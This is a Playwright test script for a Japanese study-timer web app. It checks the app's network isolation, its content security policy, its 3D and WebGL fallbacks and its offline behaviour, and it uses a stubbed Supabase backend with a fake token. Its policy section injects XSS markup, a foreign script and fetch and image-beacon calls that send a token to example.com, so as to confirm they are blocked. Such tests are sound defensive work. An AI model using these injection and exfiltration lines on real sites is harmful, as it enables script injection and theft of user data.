/* The app starts from its own address, says honestly when it cannot, and opens without a connection.
   node nettest.mjs [outdir]        (CHROME=/path/to/chrome; ONLY=own,server,...; ROOT=/other/checkout). Never talks to the real server.
   own      first visit without a server: no request leaves for another address, nothing is refused by the page's policy, the town stands
   policy   the policy really stops: smuggled markup, a foreign script, a foreign address; every feature that opens something still works
   server   the Supabase client is loaded after the first picture, its requests and its live line are allowed (answered here)
   admin    the operator page: own address only, its request to the server is allowed
   net      the 3D files do not arrive: honest text, retry brings the town; in a room a seat can be picked and the timer starts
   gl       the device cannot draw 3D: the text about the device, no retry button; seat and timer work
   offline  second visit without any connection: town and a session */
import http from 'http';import fs from 'fs';import path from 'path';import {fileURLToPath} from 'url';import {chromium} from 'playwright-core';
const HERE=path.dirname(fileURLToPath(import.meta.url)),ROOT=process.env.ROOT||path.resolve(HERE,'..'),OUT=process.argv[2]||path.join(HERE,'shots','net');fs.mkdirSync(OUT,{recursive:true});
const ONLY=(process.env.ONLY||'').split(',').filter(Boolean),on=k=>!ONLY.length||ONLY.includes(k);
const DB=fs.readFileSync(path.join(ROOT,'config.js'),'utf8').match(/supabaseUrl:"([^"]+)"/)[1];
const TYPE={'.html':'text/html; charset=utf-8','.js':'text/javascript','.css':'text/css','.json':'application/json','.webp':'image/webp','.png':'image/png','.woff2':'font/woff2','.webmanifest':'application/manifest+json'};
let withDb=false,blocked=/^$/,port=0,srv;
const serve=()=>new Promise(r=>{srv=http.createServer((q,s)=>{const u=decodeURIComponent(new URL(q.url,'http://x').pathname);if(blocked.test(u))return q.socket.destroy();
  if(u==='/config.js'&&!withDb){s.writeHead(200,{'content-type':TYPE['.js']});return s.end('window.FOCUSFAMILY_CONFIG={};')}
  const f=path.join(ROOT,u==='/'?'index.html':u);if(!f.startsWith(ROOT)||!fs.existsSync(f)||fs.statSync(f).isDirectory()){s.writeHead(404);return s.end()}
  s.writeHead(200,{'content-type':TYPE[path.extname(f)]||'application/octet-stream','cache-control':'no-cache'});fs.createReadStream(f).pipe(s)}).listen(port,()=>{port=srv.address().port;r()})});
const down=()=>new Promise(r=>{srv.close(r);srv.closeAllConnections()});
await serve();const AT=`http://localhost:${port}`;
const b=await chromium.launch(process.env.CHROME?{executablePath:process.env.CHROME}:{}).catch(()=>chromium.launch({channel:'chrome'})).catch(()=>chromium.launch({executablePath:'/opt/pw-browsers/chromium'}));
const W=ms=>new Promise(r=>setTimeout(r,ms));let fail=0;const ok=(n,c,x='')=>{if(!c)fail++;console.log(c?'ok  ':'FAIL',n,c?'':typeof x==='string'?x:JSON.stringify(x))};
const USER={nick:'ゆき',onboarded:true,helloD:'2999-12-31',avatar:{hair:0,hc:0,skin:0},city:true,map:'grand',seat:-1,hintN:9},ROOM={...USER,city:false};
async function visit({prefs,hash='#room',vp={width:390,height:844},page='/index.html',init,answer,...o}={}){
  const ctx=await b.newContext({viewport:vp,isMobile:vp.width<900,hasTouch:vp.width<900,locale:'ja-JP',timezoneId:'Asia/Tokyo',serviceWorkers:'block',...o});
  const v={ctx,out:[],bad:[],errs:[],own:[]};
  /* everything that is not this test's own server is written down and refused, or answered by the stand-in */
  await ctx.route(u=>u.origin!==AT&&/^https?:$/.test(u.protocol),async r=>{const u=r.request().url();v.out.push(u);if(answer&&u.startsWith(DB))return answer(r);return r.abort()});
  await ctx.exposeBinding('__csp',(_,x)=>v.bad.push(x));
  await ctx.addInitScript(()=>{document.addEventListener('securitypolicyviolation',e=>window.__csp(e.violatedDirective+' '+(e.blockedURI||'')+' '+(e.sourceFile||'').split('/').pop()+':'+e.lineNumber))});
  if(prefs)await ctx.addInitScript(p=>{if(!localStorage.getItem('focusfamily.v1.prefs'))localStorage.setItem('focusfamily.v1.prefs',JSON.stringify(p))},prefs);
  if(init)await ctx.addInitScript(init);
  const p=v.p=await ctx.newPage();p.on('pageerror',e=>v.errs.push(e.message));p.on('request',r=>v.own.push(new URL(r.url()).pathname));
  if(answer&&p.routeWebSocket)await p.routeWebSocket(u=>u.href.startsWith(DB.replace('http','ws')),ws=>{v.ws=true;ws.onMessage(m=>{try{const d=JSON.parse(m);if(Array.isArray(d))ws.send(JSON.stringify([d[0],d[1],d[2],'phx_reply',{status:'ok',response:{postgres_changes:[]}}]))}catch(e){}})});
  await p.goto(AT+page+(page.includes('index')?hash:''));return v}
const drawn=(p,ms=60e3)=>p.waitForFunction(()=>!document.getElementById('loading')&&document.querySelector('#stage canvas:not(.mini):not(#globe)'),null,{timeout:ms}).then(()=>true,()=>false);
const card=(p,ms=30e3)=>p.waitForFunction(()=>document.getElementById('no3d'),null,{timeout:ms}).then(()=>true,()=>false);
const shot=(p,n)=>p.screenshot({path:path.join(OUT,n+'.png')});
/* a real tap in the middle of the element, which must belong to it */
const tap=async(p,sel)=>{const l=p.locator(sel).first();await l.scrollIntoViewIfNeeded({timeout:4000}).catch(()=>{});const r=await l.boundingBox({timeout:6000}).catch(()=>null);if(!r)return false;const x=r.x+r.width/2,y=r.y+r.height/2;
  const hit=await p.evaluate(([s,x,y])=>!!document.elementFromPoint(x,y)?.closest(s),[sel,x,y]);if(!hit)return false;await p.mouse.click(x,y);await W(400);return r.height>=39.5};
const see=(p,s)=>p.evaluate(s=>{const e=document.querySelector(s);return e?.checkVisibility()?e.innerText:null},s);
const dialogs=p=>p.evaluate(()=>document.querySelectorAll('dialog[open]').forEach(d=>d.close()));
const phase=p=>p.evaluate(()=>JSON.parse(localStorage.getItem('focusfamily.v1.timer')||'{}').phase||'idle');
/* without a seat the app always starts in the town: into the library the way a student goes */
async function enter(p){await tap(p,'#n3Town button');await W(700);await tap(p,'#bcard .go');await p.waitForFunction(()=>document.querySelector('#no3d .grid button'),null,{timeout:15e3}).catch(()=>{});await W(1800);await dialogs(p)}
/* seat and session without the 3D picture, by hand */
async function study(p,name){
  ok(name+': a free seat can be picked in the list',await tap(p,'#no3d .grid button:not([class*=taken]):not(.blk)'));
  await W(900);await dialogs(p);await shot(p,name+'-seated');
  ok(name+': seated, the session bar shows',await tap(p,'#b-sess'));await W(700);
  ok(name+': start',await tap(p,'#b-start'));await W(1200);await dialogs(p);
  ok(name+': the timer runs',(await phase(p))==='focus',await phase(p));await shot(p,name+'-timer')}
const part={
async own(){const v=await visit();ok('own: the town stands behind the first dialog',await drawn(v.p));await W(2500);await shot(v.p,'own-first');
  ok('own: no request to another address',!v.out.length,v.out);ok('own: nothing refused by the policy',!v.bad.length,v.bad);ok('own: no page error',!v.errs.length,v.errs);
  ok('own: no server set, so its client is not loaded',!v.own.some(u=>u.includes('supabase')));
  const f=await v.p.evaluate(async()=>{await document.fonts.ready;return[...document.fonts].filter(f=>f.status==='error').length});const font=v.own.filter(u=>u.endsWith('.woff2')).map(u=>u.replace(/.*ff-maru-|.woff2/g,''));ok('own: letters of all three weights, only the files that are needed',['500-a','700-a','800-a'].every(x=>font.includes(x))&&font.length<=7&&font.every(x=>/^\d00-(a|b|[cd]\d+)$|\/sign\/grand$/.test(x)),[f,font]);
  /* the letters of the first view: all files together at most 220 kB (docs/design/3d-budget.md) */
  const kB=v.own.filter(u=>u.endsWith('.woff2')).reduce((a,u)=>a+fs.statSync(path.join(ROOT,new URL(u,'http://x').pathname)).size,0)/1e3;ok('own: at most 220 kB of letters',kB>0&&kB<=220,Math.round(kB));
  console.log('     letters:',font.join(' '));await v.ctx.close()},
async policy(){const v=await visit({prefs:ROOM,vp:{width:1280,height:800},acceptDownloads:true,permissions:['clipboard-read','clipboard-write']}),{p}=v;ok('policy: the room stands',await drawn(p));await W(1500);await dialogs(p);
  const pip=await p.evaluate(()=>'documentPictureInPicture'in window);
  const [,w]=pip?await Promise.all([p.evaluate(()=>document.getElementById('b-pip').click()),v.ctx.waitForEvent('page',{timeout:6000}).catch(()=>null)]):[];
  await W(1200);const inPip=pip&&await p.evaluate(()=>{const w=documentPictureInPicture.window;return w&&w.document.querySelector('b').textContent+'|'+(Math.abs(parseFloat(w.getComputedStyle(w.document.querySelector('b')).fontSize)-Math.min(w.innerWidth*.23,w.innerHeight*.46))<1?'big':'plain')});
  if(inPip)ok('policy: small timer window with its style',/\d:\d\d\|big/.test(inPip),inPip);else console.log('     small timer window: not possible in this browser, checked by its parts only');
  await p.evaluate(()=>window.documentPictureInPicture?.window?.close());
  /* music, rain and the bell are made in the page */
  await p.evaluate(()=>document.querySelector('#drawer [data-go=music]').click());await W(500);await p.evaluate(()=>document.querySelectorAll('#spkP button:not([data-sp=close])').forEach((x,i)=>i<6&&x.click()));await W(1500);await shot(p,'policy-speaker');
  /* the closet and the character creator draw with their own canvas */
  await p.evaluate(()=>{document.querySelector('#spkP .x')?.click();document.getElementById('b-cc').click()});await W(2500);await shot(p,'policy-creator');await dialogs(p);
  /* pictures made in the page: shown, kept, shared */
  const pic=await p.evaluate(async()=>{const c=document.createElement('canvas');c.width=c.height=8;c.getContext('2d').fillRect(0,0,8,8);const bl=await new Promise(r=>c.toBlob(r));const load=u=>new Promise(r=>{const i=new Image();i.onload=()=>r(true);i.onerror=()=>r(false);i.src=u});
    return[await load(URL.createObjectURL(bl)),await load(c.toDataURL()),await load("data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='8' height='8'/%3E"),(await(await fetch(URL.createObjectURL(bl))).blob()).size>0,!navigator.canShare||navigator.canShare({files:[new File([bl],'a.png',{type:'image/png'})]})!==undefined,
      await new Promise(r=>{const w=new Worker(URL.createObjectURL(new Blob(['postMessage(1)'],{type:'text/javascript'})));w.onmessage=()=>r(true);w.onerror=()=>r(false);setTimeout(r,3000,false)}),await WebAssembly.compile(new Uint8Array([0,97,115,109,1,0,0,0])).then(()=>true,()=>false)]});ok('policy: made pictures, blobs, workers, WebAssembly',pic.every(Boolean),pic);
  const mesh=await p.evaluate(()=>import('three/addons/libs/meshopt_decoder.module.js').then(async m=>{await m.MeshoptDecoder.ready;return m.MeshoptDecoder.supported}).catch(e=>e.message));ok('policy: the unpacker of the 3D files runs',mesh===true,String(mesh));
  /* a file to keep: the backup, and a calendar file in the same way */
  await p.evaluate(()=>location.hash='#prefs/data');await W(600);
  const dl=async f=>{const [d]=await Promise.all([p.waitForEvent('download',{timeout:8000}).catch(()=>null),f()]);return d&&await d.path().then(x=>fs.statSync(x).size)};
  const bk=await dl(()=>p.evaluate(()=>[...document.querySelectorAll('#v-prefs button')].find(x=>x.textContent.includes('ファイルに保存')).click()));ok('policy: the backup file is saved',bk>50,String(bk));
  const ics=await dl(()=>p.evaluate(()=>{const a=document.createElement('a');a.href=URL.createObjectURL(new Blob(['BEGIN:VCALENDAR'],{type:'text/calendar'}));a.download='a.ics';a.click()}));ok('policy: a calendar file is saved',ics>5,String(ics));
  ok('policy: nothing refused so far',!v.bad.length,v.bad);ok('policy: no page error',!v.errs.length,v.errs);ok('policy: no request to another address',!v.out.length,v.out);
  /* now what must not work */
  const evil=await p.evaluate(async()=>{const d=document.createElement('div');document.body.append(d);d.innerHTML='<img src="nothing-here.png" onerror="window.__evil=1"><svg onload="window.__evil=2"></svg>';
    const s=document.createElement('script');s.textContent='window.__evil=3';d.append(s);const f=document.createElement('script');f.src='https://example.com/x.js';d.append(f);const ev=await new Promise(r=>setTimeout(()=>{try{(0,eval)('1');r('ran')}catch(e){r('no')}}));
    const talk=await fetch('https://example.com/?token=1',{mode:'no-cors'}).then(()=>'sent',()=>'no');const img=await new Promise(r=>{const i=new Image();i.onload=()=>r('sent');i.onerror=()=>r('no');i.src='https://example.com/p.png?token=1'});await new Promise(r=>setTimeout(r,800));d.remove();return[window.__evil||0,ev,talk,img]});
  ok('policy: smuggled markup, scripts and eval do not run',evil[0]===0&&evil[1]==='no',evil);ok('policy: nothing can be sent to another address',evil[2]==='no'&&evil[3]==='no'&&!v.out.length,[evil,v.out]);await v.ctx.close()},
async server(){withDb=true;const id='11111111-1111-4111-8111-111111111111',b64=o=>Buffer.from(JSON.stringify(o)).toString('base64url'),exp=Math.floor(Date.now()/1000)+3600;
  const v=await visit({prefs:ROOM,init:()=>{/* the first frame of the page: this callback runs before the app's own, which the client waits for */requestAnimationFrame(()=>{window.__first=performance.now()})},answer:r=>{const u=new URL(r.request().url()),h={'access-control-allow-origin':'*','access-control-allow-headers':'*','access-control-allow-methods':'*'};
    const send=(x,s=200)=>r.fulfill({status:s,headers:h,contentType:'application/json',body:JSON.stringify(x)});if(r.request().method()==='OPTIONS')return r.fulfill({status:204,headers:h});
    if(u.pathname.startsWith('/auth/v1/signup'))return send({access_token:b64({alg:'HS256',typ:'JWT'})+'.'+b64({sub:id,role:'authenticated',exp,aud:'authenticated'})+'.sig',token_type:'bearer',expires_in:3600,expires_at:exp,refresh_token:'r',user:{id,aud:'authenticated',role:'authenticated',is_anonymous:true,app_metadata:{},user_metadata:{},created_at:new Date().toISOString()}});
    if(u.pathname.endsWith('/join_room'))return send('grand-1');if(u.pathname.includes('/rpc/'))return send(null);return send([])}});
  ok('server: the room stands',await drawn(v.p));await W(4000);
  ok('server: signs in and joins a room',v.out.some(u=>u.includes('/auth/v1/signup'))&&v.out.some(u=>u.includes('/rest/v1/')),v.out);ok('server: only the one server',v.out.every(u=>u.startsWith(DB)),v.out);ok('server: no standing line is opened, the app asks in turns',!v.ws);
  const t=await v.p.evaluate(()=>[window.__first,performance.getEntriesByType('resource').find(e=>e.name.includes('supabase.js'))?.startTime]);ok('server: its client is loaded after the first picture',t[0]&&t[1]>=t[0],t);
  ok('server: nothing refused by the policy',!v.bad.length,v.bad);await v.ctx.close();withDb=false},
async admin(){withDb=true;const v=await visit({page:'/admin.html',vp:{width:1280,height:800},answer:r=>r.fulfill({status:200,headers:{'access-control-allow-origin':'*','access-control-allow-headers':'*'},contentType:'application/json',body:'{"error":"bad_pass"}'})});await W(1200);
  await v.p.fill('#pass','ちがう合言葉');await v.p.click('#f button');await W(1500);await shot(v.p,'admin');
  ok('admin: asks only the one server',v.out.length>0&&v.out.every(u=>u.startsWith(DB)),v.out);ok('admin: nothing refused, no error',!v.bad.length&&!v.errs.length,[v.bad,v.errs]);await v.ctx.close();withDb=false},
async net(){blocked=/three\.module/;let v=await visit({prefs:USER});ok('net: the card comes in the town',await card(v.p));await W(600);await dialogs(v.p);await shot(v.p,'net-town');
  let x=await see(v.p,'#no3d');ok('net: says that the connection failed, not the device',x?.includes('つながりませんでした。')&&!x.includes('端末'),x);
  ok('net: retry without a connection keeps the card',await tap(v.p,'#n3Again')&&(await W(1500),(await see(v.p,'#n3Again'))==='もう一度試す'));
  ok('net: the town stands there as cards, one tap opens a place',await tap(v.p,'#n3Town button')&&(await W(500),!!await see(v.p,'#bcard .go')));await shot(v.p,'net-places');await v.p.evaluate(()=>document.getElementById('bcard').hidden=true);
  blocked=/^$/;await tap(v.p,'#n3Again');ok('net: retry brings the town',await drawn(v.p));ok('net: the card is gone, the list is back in the sheet of places',await v.p.evaluate(()=>!document.getElementById('no3d')&&!!document.getElementById('list').closest('#places')));await W(1500);await shot(v.p,'net-back');ok('net: no page error',!v.errs.length,v.errs);await v.ctx.close();
  blocked=/three\.module/;for(const [n,vp] of [['net-room',{width:390,height:664}],['net-room-320',{width:320,height:568}],['net-room-land',{width:844,height:390}],['net-room-pc',{width:1280,height:800}]]){v=await visit({prefs:ROOM,vp});await card(v.p);await W(600);await dialogs(v.p);await enter(v.p);await shot(v.p,n);
    ok(n+': retry button and list in view',await v.p.evaluate(()=>{const r=q=>document.querySelector(q).getBoundingClientRect(),a=r('#n3Again'),g=(document.querySelector('#no3d .grid button')||document.body).getBoundingClientRect(),c=r('#no3d');return g.width<99&& a.top>0&&a.bottom<innerHeight&&g.top<c.bottom-8&&g.bottom<=innerHeight}));
    if(n==='net-room')await study(v.p,n);await v.ctx.close()}blocked=/^$/},
async gl(){const v=await visit({prefs:ROOM,init:()=>{const g=HTMLCanvasElement.prototype.getContext;HTMLCanvasElement.prototype.getContext=function(k,...a){return/webgl/.test(k)?null:g.call(this,k,...a)}}});ok('gl: the card comes',await card(v.p));await W(600);await dialogs(v.p);await shot(v.p,'gl-town');
  const x=await see(v.p,'#no3d');ok('gl: speaks of the device, no retry button',x?.includes('この端末では立体表示ができませんでした')&&!x.includes('もう一度'),x);await enter(v.p);await shot(v.p,'gl');await study(v.p,'gl');await v.ctx.close();
  const w=await visit({prefs:ROOM,init:()=>{HTMLCanvasElement.prototype.getContext=(g=>function(k,...a){return/webgl/.test(k)?null:g.call(this,k,...a)})(HTMLCanvasElement.prototype.getContext)}});await card(w.p);await W(600);await dialogs(w.p);
  ok('gl: はじめる in the bar takes a seat here too',await tap(w.p,'#m-go')&&(await W(2500),await dialogs(w.p),await tap(w.p,'#b-start'))&&(await W(1200),(await phase(w.p))==='focus'),await phase(w.p));await w.ctx.close()},
async offline(){const v=await visit({prefs:{...ROOM,seat:5},serviceWorkers:'allow'});ok('offline: first visit stands',await drawn(v.p));/* until everything this visit loaded is kept */
  let left=['?'];for(let i=0;i<40&&left.length;i++){await W(1500);left=await v.p.evaluate(async()=>{const c=await caches.open((await caches.keys())[0]||'x'),l=performance.getEntriesByType('resource').map(e=>e.name).filter(u=>u.startsWith(location.origin)&&!u.endsWith('/config.js')&&!/\/(sw\.js|worker\.js|version\.json)$/.test(u)).concat(new URL('places/s/roof.webp',location).href);const r=await Promise.all(l.map(async u=>await c.match(u,{ignoreSearch:/(camera|places\/s\/roof)\.webp$/.test(u)})?0:u.split('/').pop()));return r.filter(Boolean)})}ok('offline: every file of the first visit is kept',!left.length,left);
  console.log('     kept files:',await v.p.evaluate(async()=>(await(await caches.open((await caches.keys())[0])).keys()).length));await down();
  await v.p.goto(AT+'/index.html?utm_source=x#room').catch(e=>console.log(e.message));ok('offline: the room stands without a connection',await drawn(v.p));await W(1000);await dialogs(v.p);
  await W(4000);if(!await see(v.p,'#b-start'))ok('offline: the session bar',await tap(v.p,'#b-sess'));await W(700);await tap(v.p,'#b-start');await W(1200);await dialogs(v.p);ok('offline: a session starts',(await phase(v.p))==='focus',await phase(v.p));
  const f=await v.p.evaluate(async()=>{await document.fonts.ready;return[...document.fonts].filter(f=>f.status==='loaded').length});ok('offline: the letters are there',f>=3,String(f));const gone=await v.p.evaluate(()=>[...document.images].filter(i=>i.checkVisibility()&&i.complete&&!i.naturalWidth).map(i=>i.getAttribute('src')));ok('offline: no broken picture on the screen',!gone.length,gone);await shot(v.p,'offline');
  /* the pages beside the app: help/ is kept, the others say why they do not open and lead back */
  const page=async d=>{await v.p.goto(AT+'/'+d+'/',{waitUntil:'commit'}).catch(e=>console.log(e.message));await W(1500);return v.p.evaluate(()=>[document.querySelector('h1')?.innerText,document.querySelectorAll('a[href^="tel:"]').length,document.fonts.check('700 16px "FF Maru"')])};
  const h=await page('help');ok('offline: help opens, with the numbers to call',h[0]?.includes('こまったとき')&&h[1]>=2,h);await shot(v.p,'offline-help');
  const a=await page('privacy');ok('offline: another page says why it does not open',a[0]==='いまはつながっていません',a);await v.p.click('.offpage a:not([href^="tel:"])');ok('offline: and leads back to the app',await drawn(v.p));await v.ctx.close();await serve()}
};
setTimeout(()=>{console.log('FAIL timeout');process.exit(1)},400e3);
for(const k in part)if(on(k))try{blocked=/^$/;withDb=false;await part[k]()}catch(e){ok(k+' ran to the end',false,e.message.split('\n')[0])}
await b.close();srv.close();console.log(fail?fail+' failed':'all passed');process.exit(fail?1:0);
